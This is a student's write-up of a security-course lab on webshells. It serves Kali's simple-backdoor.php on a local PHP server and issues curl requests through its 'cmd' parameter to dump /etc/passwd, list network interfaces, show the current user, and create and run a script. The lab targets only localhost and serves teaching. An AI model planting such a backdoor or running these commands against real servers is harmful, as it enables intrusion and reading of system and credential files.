# Assignment 7.1 WebShells

Preparation

On Kali, create a directory for this purpose called webshell.  In this directory

●   Create a file with html content called index.html. 

●   Copy /usr/share/webshells/php/simple-backdoor.php to the directory

```sh
<!DOCTYPE html>
<html>
<head>
    <title>My Website</title>
</head>
<body>
    <h1>Welcome to My Website</h1>
    <p>This is a paragraph of text on my first web page.</p>
</body>
</html>
```

`cp /usr/share/webshells/php/simple-backdoor.php . `


***
# PHP Web Server

1. `php -S 127.0.0.1:8090 -t .`

2. In a different terminal `cat simple-backdoor.php`

<img width="536" height="317" alt="image" src="https://github.com/user-attachments/assets/e9e4e31f-6d89-412d-9d31-0f55a6474b9f" />

Note that the Get Request Parameter 'cmd' contains the string to be executed. To use it properly, spaces need to be replaced with '+'. Not all webshells have this issue.

3.Open another terminal and examine the contents of your php file. This extraordinarily simple file has been a tool used in many exploits.

 `curl http://127.0.0.1:8090/simple-backdoor.php?cmd=cat+/etc/passwd `

<img width="720" height="664" alt="image" src="https://github.com/user-attachments/assets/24e0fa5f-476a-4882-b96e-89af9cea436a" />


***

### Script 

1. Try using your webshell and echo to create a script.sh file that has an arbitrary command in it.

```sh
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+echo+roxi+rules+the+world+>+script.sh"
curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=echo+echo+roxi+rules+the+world+>+script.sh"
```

2. Make it executable `curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=chmod+755+script.sh"`

3. Run the script `curl "http://127.0.0.1:8090/simple-backdoor.php?cmd=bash+script.sh"`

### Deliverable 1: Provide a screenshot of your own /etc/passwd dump similar to the one below

<img width="720" height="664" alt="image" src="https://github.com/user-attachments/assets/24e0fa5f-476a-4882-b96e-89af9cea436a" />

### Deliverable 2. Continuing your use of curl or your webbrowser and webshell, get/do the following:

●   IP Address Information `curl http://127.0.0.1:8090/simple-backdoor.php?cmd=ip+a`

<img width="797" height="243" alt="image" src="https://github.com/user-attachments/assets/fdbc88b0-5b48-49b6-a7de-fa47000573fa" />

●   Current User `curl http://127.0.0.1:8090/simple-backdoor.php?cmd=whoami`

<img width="517" height="94" alt="image" src="https://github.com/user-attachments/assets/d9fff95f-3ff4-4325-a92f-500657993811" />

●   Try using your webshell and echo to create a script.sh file that has an arbitrary command in it. Change script.sh to executable, Run your script.sh file…here's an example:

<img width="588" height="97" alt="image" src="https://github.com/user-attachments/assets/44e31957-b296-49d1-8666-445c769c737c" />
